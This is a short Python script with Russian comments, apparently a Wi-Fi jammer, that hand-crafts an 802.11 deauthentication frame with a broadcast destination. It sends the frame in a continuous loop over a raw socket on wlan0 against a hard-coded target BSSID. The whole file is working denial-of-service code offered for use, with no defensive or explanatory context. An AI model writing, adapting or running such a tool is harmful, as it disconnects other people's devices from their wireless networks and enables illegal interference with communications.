#!/usr/bin/env python3
import socket
import struct
import time
import threading

class RawSocketJammer:
    def __init__(self):
        self.running = False
        
    def create_deauth_packet(self, bssid):
        """Создание deauth пакета вручную"""
        # RadioTap header
        radiotap_header = struct.pack(
            '<BBHL', 
            0x00,  # version
            0x00,  # pad
            0x000c,  # length
            0x00008004  # present flags
        )
        
        # IEEE 802.11 deauth frame
        deauth_frame = struct.pack(
            '<HH6s6s6sH',
            0x00c0,  # frame control
            0x0000,  # duration
            bytes.fromhex('ffffffffffff'),  # destination
            bytes.fromhex(bssid.replace(':', '')),  # source
            bytes.fromhex(bssid.replace(':', '')),  # BSSID
            0x0007  # reason code
        )
        
        return radiotap_header + deauth_frame
    
    def jam_network(self, bssid):
        """Глушение через raw socket"""
        try:
            # Создаем raw socket
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
            sock.bind(("wlan0", 0))
            
            packet = self.create_deauth_packet(bssid)
            sent = 0
            
            while self.running:
                sock.send(packet)
                sent += 1
                if sent % 100 == 0:
                    print(f"[+] Отправлено пакетов: {sent}")
                time.sleep(0.01)
                
            sock.close()
            
        except Exception as e:
            print(f"[-] Ошибка: {e}")

# Использование
jammer = RawSocketJammer()
jammer.running = True
jammer.jam_network("A6:24:21:8C:5D:AD")  # Замените на целевой BSSID
